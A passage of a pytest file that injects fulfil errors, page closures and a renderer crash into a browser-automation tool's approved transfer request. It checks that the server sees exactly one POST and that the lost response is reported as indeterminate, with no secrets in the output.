    ("crash", "target_response"),         # the renderer crashed before the handoff
])
@pytest.mark.parametrize("repeat", range(5))
def test_r4_5_r5_1_2_a_lost_target_response_is_response_lost_with_exactly_one_post(
    servers, monkeypatch, mode: str, stage: str, repeat: int,
):
    """R4-5, R5-1, R5-2: the target POST reached the server, then its response could not be
    handed to a live renderer. The send is "response_lost" (timeout or "target_response"),
    and the server sees exactly one POST: a page closed through `SessionGate.close_page`
    (teardown included) aborts the paused route first, so Chromium never resends it."""
    from base_harness.tools import browser_session

    original = browser_session._AuthRoute.fulfill

    class Lossy:
        def __init__(self, route: Any, gate: Any) -> None:
            self._route, self._gate = route, gate

        def __getattr__(self, name: str) -> Any:
            return getattr(self._route, name)

        def fulfill(self, **options: Any) -> None:
            page = self._gate._page
            if mode == "fulfill_error":
                raise RuntimeError("renderer refused the response")
            if mode == "close_before":
                self._gate.close_page()
            if mode == "crash":
                cdp = page.context.new_cdp_session(page)
                with contextlib.suppress(Exception):
                    cdp.send("Page.crash")
                deadline = time.monotonic() + 5
                while not self._gate.renderer_gone() and time.monotonic() < deadline:
                    time.sleep(0.05)
            self._route.fulfill(**options)
            if mode == "close_after":
                self._gate.close_page()  # Playwright returned normally; the page is gone

    def fulfill(self: Any, **options: Any) -> None:
        if self.request.url.endswith("/api/transfer"):
            self._route = Lossy(self._route, self._gate)
        original(self, **options)

    monkeypatch.setattr(browser_session._AuthRoute, "fulfill", fulfill)
    h = _setup(servers, ["/transfer", "/api/me"])
    a = h["a"]
    h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST",
                                       a + "/api/transfer", max_calls=1))
    result = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer",
        "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
        "fields": [{"selector": "#amount", "value": "5"}], "action_submit_selector": "#send",
    })
    time.sleep(0.3)  # a late unrouted resend would land here
    posts = [e for e in servers.entries("A") if e["method"] == "POST"]
    assert len(posts) == 1, [e["headers"].get("authorization", "")[:12] for e in posts]
    assert posts[0]["path"] == "/api/transfer"
    assert posts[0]["headers"]["authorization"] == "Bearer " + TOKEN
    data = json.loads(result.content)
    assert data["outcome"] == "indeterminate" and data["target_sent"] is True
    assert data["target_response_state"] == "response_lost"
    assert data["failed_stage"] == stage, data
    assert data["session_lost"] is False
    assert _secret_free(result.content)
